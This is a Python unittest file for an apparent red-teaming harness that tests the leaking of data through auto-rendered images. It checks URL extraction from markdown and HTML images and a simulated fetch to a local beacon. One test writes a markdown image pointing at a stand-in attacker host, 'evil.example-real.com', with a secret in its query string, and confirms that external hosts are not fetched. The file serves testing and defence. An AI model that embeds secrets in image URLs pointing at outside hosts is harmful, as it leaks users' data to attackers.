import unittest
import urllib.request
from periscope.beacon import BeaconServer
from periscope.exfil import extract_image_urls, autorender_fetch


class TestExtractImageUrls(unittest.TestCase):
    def test_markdown_image(self):
        urls = extract_image_urls("text ![status](http://h/collect?d=X) more")
        self.assertEqual(urls, ["http://h/collect?d=X"])

    def test_html_img_tag(self):
        urls = extract_image_urls('<img src="https://h/c?d=Y" alt="s">')
        self.assertEqual(urls, ["https://h/c?d=Y"])

    def test_ignores_plain_links_and_non_image(self):
        # a regular markdown link (no leading !) is not an auto-loaded image
        self.assertEqual(extract_image_urls("[click](http://h/page)"), [])

    def test_ignores_non_http_schemes(self):
        self.assertEqual(extract_image_urls("![x](data:image/png;base64,AAAA)"), [])

    def test_multiple_images_in_order(self):
        urls = extract_image_urls("![a](http://h/1) and ![b](https://h/2)")
        self.assertEqual(urls, ["http://h/1", "https://h/2"])

    def test_no_images(self):
        self.assertEqual(extract_image_urls("just prose, no images"), [])

    def test_titled_markdown_image(self):
        # CommonMark allows a title after the URL: ![alt](url "title")
        urls = extract_image_urls('![status](http://h/collect?d=X "tracking pixel")')
        self.assertEqual(urls, ["http://h/collect?d=X"])

    def test_angle_bracket_markdown_image(self):
        urls = extract_image_urls("![status](<http://h/collect?d=X>)")
        self.assertEqual(urls, ["http://h/collect?d=X"])

    def test_angle_bracket_with_title(self):
        urls = extract_image_urls("![s](<https://h/c?d=Y> 'pixel')")
        self.assertEqual(urls, ["https://h/c?d=Y"])


class TestAutorenderFetch(unittest.TestCase):
    def test_fires_real_get_to_beacon(self):
        with BeaconServer() as b:
            text = f"Here is the summary.\n\n![status]({b.collect_url}?d=SEKRET-9F3X)"
            attempted = autorender_fetch(text)
            self.assertEqual(attempted, [f"{b.collect_url}?d=SEKRET-9F3X"])
            self.assertEqual(len(b.hits), 1)
            self.assertEqual(b.hits[0]["params"].get("d"), "SEKRET-9F3X")

    def test_no_images_fires_nothing(self):
        with BeaconServer() as b:
            attempted = autorender_fetch("no images here")
            self.assertEqual(attempted, [])
            self.assertEqual(b.hits, [])

    def test_swallows_unreachable_url(self):
        # a dead loopback host must not raise; it is still reported as attempted
        attempted = autorender_fetch("![x](http://127.0.0.1:1/collect?d=Z)")
        self.assertEqual(attempted, ["http://127.0.0.1:1/collect?d=Z"])

    def test_per_url_isolation_dead_then_live(self):
        # an earlier dead URL must not stop a later live beacon from firing
        with BeaconServer() as b:
            autorender_fetch(f"![dead](http://127.0.0.1:1/x?d=A) ![live]({b.collect_url}?d=B)")
            self.assertEqual([h["params"].get("d") for h in b.hits], ["B"])

    def test_does_not_egress_to_external_host(self):
        # §13: a real external host the model emits must never be fetched
        calls = []

        def spy(url, timeout=5):
            calls.append(url)
            raise RuntimeError("should not be reachable")

        urls = autorender_fetch(
            "![evil](https://evil.example-real.com/c?d=SEKRET-9F3X) "
            "![ok](http://127.0.0.1:9/c?d=S)",
            fetch=spy,
        )
        self.assertIn("https://evil.example-real.com/c?d=SEKRET-9F3X", urls)   # surface saw it
        self.assertNotIn("https://evil.example-real.com/c?d=SEKRET-9F3X", calls)  # but never fetched
        self.assertIn("http://127.0.0.1:9/c?d=S", calls)                       # loopback IS fetched

    def test_allow_external_opt_in_fetches_external(self):
        calls = []

        def spy(url, timeout=5):
            calls.append(url)
            raise RuntimeError("blocked")

        autorender_fetch("![x](https://h.real-domain.net/c?d=S)", fetch=spy, allow_external=True)
        self.assertIn("https://h.real-domain.net/c?d=S", calls)


if __name__ == "__main__":
    unittest.main()
